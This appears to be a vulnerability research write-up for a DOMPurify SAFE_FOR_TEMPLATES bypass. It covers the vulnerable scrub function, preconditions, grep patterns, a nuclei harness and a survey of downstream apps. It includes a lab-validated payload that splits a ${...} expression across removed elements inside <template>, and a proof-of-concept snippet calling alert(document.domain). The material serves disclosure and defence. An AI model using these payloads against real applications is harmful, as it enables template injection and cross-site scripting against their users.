# GHSA-gvmj-g25r-r7wr / CVE-2026-65900 — DOMPurify SAFE_FOR_TEMPLATES bypass in `<template>` content

## Summary

DOMPurify's `SAFE_FOR_TEMPLATES: true` option is documented to strip template
expressions (`${...}`, `{{...}}`, `<%...%>`) from sanitized output so a downstream
template engine cannot evaluate attacker-controlled content. When DOMPurify is used
with a DOM output mode (`RETURN_DOM: true`, `RETURN_DOM_FRAGMENT: true`, or
`IN_PLACE: true`), template expressions inside a `<template>` element's content
fragment can survive sanitization. DOMPurify removes disallowed elements (e.g.
custom elements such as `<x-a>`) with `KEEP_CONTENT: true` (the default), which moves
their text children into `<template>.content` as separate adjacent text nodes (`$`
and `{...}`). Each fragment is individually clean for the template regexes, and the
final `_scrubTemplateExpressions()` pass calls `node.normalize()` and creates a
`NodeIterator` rooted at the output node — neither of which descends into
`<template>.content` (it is a separate `DocumentFragment` outside the normal child
tree). After a downstream consumer normalizes or reads the template content, the
fragments reassemble into a complete `${...}` expression. The string output path
(default) is **not** affected because the final regex scrub runs on the serialized
HTML string, where `<template>` content is visible.

Empirically the `_scrubTemplateExpressions` blind spot is present in DOMPurify
**3.4.4 – 3.4.7** and fixed in **3.4.8**. The advisory metadata states affected
`>=3.0.0 <3.4.7` and patched `3.4.8`, but 3.4.7 is still vulnerable (measured) and
the fix only lands in 3.4.8. Older 3.x lines have related but different DOM-output
behaviour (see Preconditions). The `software.version` requested for this task,
**3.4.16**, already contains the fix and is **not affected**.

## Package

- Ecosystem: **npm**
- Package: **dompurify** (repo `cure53/DOMPurify`)
- Advisory affected versions: `>=3.0.0 <3.4.7`
- Advisory patched version: `3.4.8`
- Empirical vulnerable range for the `<template>.content` bug: `>=3.4.4 <3.4.8`
  (3.4.4, 3.4.6, 3.4.7 measured vulnerable; 3.4.8 measured fixed)
- Empirical notes for earlier 3.x: 3.0.0 is vulnerable in `RETURN_DOM` (no post-walk
  scrub at all for DOM output); 3.4.0–3.4.3 `RETURN_DOM` performs
  `body.normalize()` + regex scrub of `body.innerHTML` + reparse, which does catch
  `<template>` content, but `IN_PLACE` has no such pass and is vulnerable (3.4.3
  measured: `IN_PLACE` vulnerable, `RETURN_DOM` fixed).
- Fix commits:
  - `126b965fa45db9810655d04c98681cb3d05fbe7f` — "Cure53 template scrub (#1421)" on
    `main` (2026-05-29): adds the `node.querySelectorAll('template')` recursion to
    `_scrubTemplateExpressions`.
  - `bcdd8285412dc9c4c149652aed2d712e790d6ccf` — "release: 3.4.8 (#1439)" on the
    3.4.x line (2026-06-03), contains the same change. `3.4.7`
    (`ca30f070c360df162a3e3848e80e6fd3c9e74bff`) does not.
- Regression tests added by the fix: `test/test-suite.js` module
  `Regression — template.content traversal bypass` (three tests: RETURN_DOM,
  IN_PLACE, nested template.content), using DOM-node input with `$` and
  `{constructor.constructor("alert(1)")()` text nodes inside `<template>.content`.

## Sink

Public API: `DOMPurify.sanitize(dirty, cfg)` where `cfg` enables both
`SAFE_FOR_TEMPLATES: true` and a DOM output mode.

Relevant signatures (from `src/purify.ts` / `types`):

```ts
sanitize(dirty: string | Node, cfg: Config & { RETURN_DOM: true }): Node;
sanitize(dirty: string | Node, cfg: Config & { RETURN_DOM_FRAGMENT: true }): DocumentFragment;
sanitize(dirty: Node, cfg: Config & { IN_PLACE: true }): Node;
```

Internal sink: `_scrubTemplateExpressions(node: Element): void` in `src/purify.ts`
(3.4.4–3.4.7, around line 1115). Vulnerable version:

```ts
const _scrubTemplateExpressions = function (node: Element): void {
  node.normalize();                       // does NOT normalize <template>.content
  const walker = createNodeIterator.call( // NodeIterator does NOT enter <template>.content
    node.ownerDocument || node,
    node,
    NodeFilter.SHOW_TEXT | NodeFilter.SHOW_COMMENT |
    NodeFilter.SHOW_CDATA_SECTION | NodeFilter.SHOW_PROCESSING_INSTRUCTION,
    null
  );
  // ... scrub each character-data node found ...
};
```

Called from the DOM return paths:

```ts
if (IN_PLACE) {
  if (SAFE_FOR_TEMPLATES) _scrubTemplateExpressions(dirty as Element);
  return dirty;
}
if (RETURN_DOM) {
  if (SAFE_FOR_TEMPLATES) _scrubTemplateExpressions(body);
  ...
}
```

Fixed version (3.4.8) appends, inside `_scrubTemplateExpressions`:

```ts
const templates = node.querySelectorAll?.('template') ?? [];
arrayForEach(Array.from(templates), (tmpl: HTMLTemplateElement) => {
  if (_isDocumentFragment(tmpl.content)) {
    _scrubTemplateExpressions(tmpl.content as unknown as Element);
  }
});
```

Minimal vulnerable snippet (Node + jsdom):

```js
const { JSDOM } = require('jsdom');
const createDOMPurify = require('dompurify');
const window = new JSDOM('').window;
const DOMPurify = createDOMPurify(window);

const dirty = '<p>x</p><template>' +
  '<x-a>$</x-a><x-b>{alert(document.domain)}</x-b>' +
  '</template>';

const clean = DOMPurify.sanitize(dirty, {
  RETURN_DOM: true,
  SAFE_FOR_TEMPLATES: true,
});

const tmpl = clean.querySelector('template');
tmpl.content.normalize();          // template engines do this before reading
console.log(tmpl.content.textContent);
// 3.4.7 -> "${alert(document.domain)}"   (bypass)
// 3.4.8 -> " "                           (scrubbed)
```

## Preconditions

All of these must hold for the `<template>` bypass:

1. `SAFE_FOR_TEMPLATES: true` — non-default (`false` by default).
2. A DOM output mode — non-default:
   - `RETURN_DOM: true`, or
   - `RETURN_DOM: true` + `RETURN_DOM_FRAGMENT: true`, or
   - `IN_PLACE: true` (requires a DOM `Node` as `dirty`; a string silently disables
     `IN_PLACE` in 3.4.x).
3. `KEEP_CONTENT` must be true (the default) so the text inside removed elements is
   moved into the parent (template content) as adjacent text nodes.
4. A disallowed element must be removable between the fragments (custom elements like
   `<x-a>` are not in the default `ALLOWED_TAGS`; `FORBID_CONTENTS` does not include
   them). Any element removed with `KEEP_CONTENT` that separates text works.
5. `<template>` must be allowed: it is in DOMPurify's default `ALLOWED_TAGS`, but an
   app that sets `ALLOWED_TAGS` to a list without `template`, or that lists
   `template` in `FORBID_TAGS`, blocks the vector.
6. For string input with `RETURN_DOM`, the template must end up in the document
   `<body>` that DOMPurify returns. A payload whose first tag is `<template>` is
   parsed into `<head>` by `DOMParser` and never returned; prefixing any body-level
   element (e.g. `<p>x</p>`) fixes that. DOM-node input (`IN_PLACE` or passing a
   node to `sanitize`) has no such issue.
7. Downstream, the application (or template engine) must actually read/process the
   `<template>` content and evaluate template expressions. DOMPurify itself does not
   execute anything.

Defaults that are safe:

- Default string output (`RETURN_DOM`/`IN_PLACE` false): the final
  `serializedHTML = stringReplace(serializedHTML, TMPLIT_EXPR, ' ')` runs on the
  serialized HTML, where `<template>` content is serialized inline, so the
  expression is stripped. **Not affected.**
- `SAFE_FOR_TEMPLATES: false` (default): nothing to bypass (this is the normal XSS
  hardening surface, not this bug).
- `KEEP_CONTENT: false`: removed elements' text is dropped, so the fragments do not
  survive.
- `FORBID_TAGS: ['template']` or an explicit `ALLOWED_TAGS` without `template`.

Version nuances:

- 3.4.4 – 3.4.7: vulnerable in `RETURN_DOM`, `RETURN_DOM_FRAGMENT`, `IN_PLACE`.
- 3.4.8 – 3.4.16+ (including the requested 3.4.16): fixed.
- 3.4.0 – 3.4.3: `RETURN_DOM`/`RETURN_DOM_FRAGMENT` scrub via
  `body.normalize()` + regex over `body.innerHTML` + reparse (template content is
  visible in the serialized string), so not vulnerable there; `IN_PLACE` has no
  post-walk scrub and is vulnerable (3.4.3 measured).
- 3.0.0 – 3.3.x: no post-walk normalization pass for DOM output at all; split
  expressions survive in DOM output generally (3.0.0 `RETURN_DOM` measured
  vulnerable). [INFERENCE for 3.1–3.3 from source inspection, not lab-tested.]

Runtime: browser DOM or jsdom (Node). Tested with Node 22 + jsdom 26.1.0. No
network, no special flags.

## Spotting it in an app

Grep / semgrep-style patterns for vulnerable call sites:

```text
# SAFE_FOR_TEMPLATES together with a DOM output mode in the same call/config
SAFE_FOR_TEMPLATES\s*:\s*true
RETURN_DOM\s*:\s*true
RETURN_DOM_FRAGMENT\s*:\s*true
IN_PLACE\s*:\s*true

# DOMPurify call spanning multiple lines (search the surrounding config object)
DOMPurify\.sanitize\s*\(

# After sanitizing, code that reads template content (amplifier / consumer)
querySelectorAll?\(\s*['"]template['"]\s*\)
\.content\.(textContent|innerHTML)
\.content\.normalize\(
new Function\(|eval\(|template literal interpolation of sanitized DOM
```

Check the app's `ALLOWED_TAGS` / `FORBID_TAGS` for `template`: if `template` is
forbidden or the allowlist omits it, the vector is blocked.

Lockfile lines indicating an affected version (npm):

```text
package-lock.json:
  "node_modules/dompurify": { "version": "3.4.7" }
  "dompurify": "^3.4.4"   (resolved 3.4.4–3.4.7)
yarn.lock:
  dompurify@^3.4.0:
    version "3.4.7"
pnpm-lock.yaml:
  dompurify@3.4.7:
```

Any resolved `dompurify` version in `>=3.4.4 <3.4.8` is vulnerable to this exact
`<template>.content` bug when the config preconditions hold; the advisory range
`>=3.0.0 <3.4.7` is broader than the measured template bug (see Package).

## Payloads

1. `${...}` split over two custom elements inside `<template>` (main payload,
   lab-validated):

   ```html
   <p>x</p><template><x-a>$</x-a><x-b>{DOMPURIFY_TEMPLATE_BYPASS_7f3a}</x-b></template>
   ```

   - `RETURN_DOM` / `RETURN_DOM_FRAGMENT`: the `<p>x</p>` prefix puts the template
     in `<body>`. Vulnerable builds return
     `template_text = "${DOMPURIFY_TEMPLATE_BYPASS_7f3a}"` after `normalize()`;
     fixed builds return `" "`.
   - `IN_PLACE`: drop the `<p>x</p>` and pass the parsed container as a DOM node.

2. `{{...}}` and `<%...%>` variants. With the same two-way split they do **not**
   work for every engine syntax because `MUSTACHE_EXPR` (`/{{[\w\W]*|^[\w\W]*}}/g`)
   and `ERB_EXPR` (`/<%[\w\W]*|^[\w\W]*%>/g`) also match a fragment that *starts*
   with `{{`/`<%` or *ends* with `}}`/`%>`. A three-way split (e.g.
   `<x-a>{</x-a><x-b>{marker}</x-b><x-c>}</x-c>` or `<` / `%marker%` / `>`) would
   keep every fragment clean and reassemble after `normalize()`. [INFERENCE — not
   lab-tested here.]

3. What the attacker gets: a fully formed template expression in the sanitized DOM
   output. If the consuming template engine evaluates it, that is template
   injection — XSS in client-side contexts, and potentially RCE in server-side
   template-literal/eval contexts (e.g. `new Function('return `' + content + '`')`).
   DOMPurify itself executes nothing; the bypass only defeats SAFE_FOR_TEMPLATES.

## Harness

- `harness/Dockerfile` — Node 22, installs `dompurify@${VERSION}` and `jsdom@26.1.0`,
  runs `harness/server.js`. `VERSION` is a build arg so the same harness builds both
  sides.
- `harness/server.js` — HTTP wrapper:
  - `GET /` — readiness (`DOMPurify SAFE_FOR_TEMPLATES harness` + version).
  - `POST /sanitize` — body is the HTML to sanitize. Modes:
    - default (`return_dom`): `DOMPurify.sanitize(body, {RETURN_DOM: true, SAFE_FOR_TEMPLATES: true})`
    - `?mode=return_dom_fragment`: adds `RETURN_DOM_FRAGMENT: true`
    - `?mode=in_place`: builds a DOM container from the body and calls
      `sanitize(container, {IN_PLACE: true, SAFE_FOR_TEMPLATES: true})`
    - Response JSON includes `template_found`, `template_text` (after
      `tmpl.content.normalize()`), `template_nodes`, `sanitized_html`, `version`.
- `lab.json` — `vuln` builds `h-vuln` with `VERSION=3.4.7`; `fixed` builds `h-fixed`
  with `VERSION=3.4.8`; both run container `h` on port 8080, ready `/`.
- `GHSA-gvmj-g25r-r7wr-harness.yaml` — id `ghsa-gvmj-g25r-r7wr-harness`, POSTs
  `<p>x</p><template><x-a>$</x-a><x-b>{{marker}}</x-b></template>` to
  `{{BaseURL}}/sanitize` with `variables.marker = "{DOMPURIFY_TEMPLATE_BYPASS_7f3a}"`,
  and requires status 200 + `"template_found":true` +
  `"template_text":"${DOMPURIFY_TEMPLATE_BYPASS_7f3a}"`.

Rebuild and validate:

```text
lab build h-vuln harness --build-arg VERSION=3.4.7
lab run h h-vuln --port 8080
lab nuclei GHSA-gvmj-g25r-r7wr-harness.yaml http://127.0.0.1:<vuln-port>    # MATCH
lab stop h
lab build h-fixed harness --build-arg VERSION=3.4.8
lab run h h-fixed --port 8080
lab nuclei GHSA-gvmj-g25r-r7wr-harness.yaml http://127.0.0.1:<fixed-port>   # NO MATCH
```

## Downstream apps assessed

Search method: GitHub code search for `SAFE_FOR_TEMPLATES` together with `RETURN_DOM`,
`RETURN_DOM_FRAGMENT`, `IN_PLACE`, then static review of the matching source files
(raw.githubusercontent.com fetch) and their `package.json`/lockfile where available.
No application was found that reaches the sink with an attacker-controlled
`<template>`: every app that sets both options either forbids/omits `template` or
pins a fixed DOMPurify version, and most apps use `SAFE_FOR_TEMPLATES` only with the
safe string output.

| app | stars | library version | reachable? | auth | status |
|---|---|---|---|---|---|
| roundcube-next/roundcube-mail | 49 | not pinned in package.json (browser global) | no — `FORBID_TAGS` includes `template` | n/a | not affected |
| LearningCircuit/local-deep-research | 9927 | ^3.5.2 (fixed) | no — `RETURN_DOM: false`, string output; `ALLOWED_TAGS` excludes `template` | n/a | not affected |
| Worklenz/worklenz | 3340 | ^3.5.0 (fixed) | no — string output | n/a | not affected |
| modstart-lib/aigcpanel | 5963 | ^3.4.17 (fixed) | no — string output | n/a | not affected |
| coollabsio/coolify | 68871 | vendored `purify.min.js` | no — `SAFE_FOR_TEMPLATES: false`, `RETURN_DOM: false` | n/a | not affected |
| MansiVisuals/ViTransfer | 77 | not checked | no — `RETURN_DOM: false`, string output | n/a | not affected |
| josiah-nelson/SFPLiberate | 81 | not checked | no — string output | n/a | not affected |
| Feather-2/Burner-X | 1814 | not checked | no — `RETURN_DOM: false`, string output | n/a | not affected |
| softmaple/softmaple | 160 | not checked | no — string output | n/a | not affected |
| kkeeth/homepage | 2 | not checked | no — `ALLOWED_TAGS` excludes `template` | n/a | not affected |
| VeVitOfficial/VeVit-Web-Monorepo | 0 | not checked | no — `FORBID_TAGS` includes `template` | n/a | not affected |
| grafana/grafana-pathfinder-app | 25 | not checked | no — `SAFE_FOR_TEMPLATES: false` | n/a | not affected |
| fourier-channel/technetium | 2 | floor 3.4.17 | no — does not use `SAFE_FOR_TEMPLATES`/`IN_PLACE` | n/a | not affected |

No downstream template was produced; no potential new finding was identified.

## Not yet tried

- Empirical test of DOMPurify 3.1.x–3.3.x DOM-output behaviour (source-inspected
  only; expected to be vulnerable like 3.0.0 because there is no post-walk
  normalization pass for DOM output).
- Empirical test of `{{...}}` and `<%...%>` three-way-split payloads (reasoned from
  `regexp.ts` only).
- Downstream search for apps that pass DOMPurify options through a wrapper or enable
  `RETURN_DOM` dynamically from configuration, or that add `template` back via
  `ADD_TAGS` while setting `SAFE_FOR_TEMPLATES: true` and a DOM output mode.
- Building/running any downstream app image: none of the reviewed apps could reach
  the sink, so no app was stood up.
- Server-side (Node/jsdom) applications using DOMPurify with `RETURN_DOM` + template
  rendering (e.g. email/HTML renderers, SSR markdown pipelines); not found in the
  top search results.
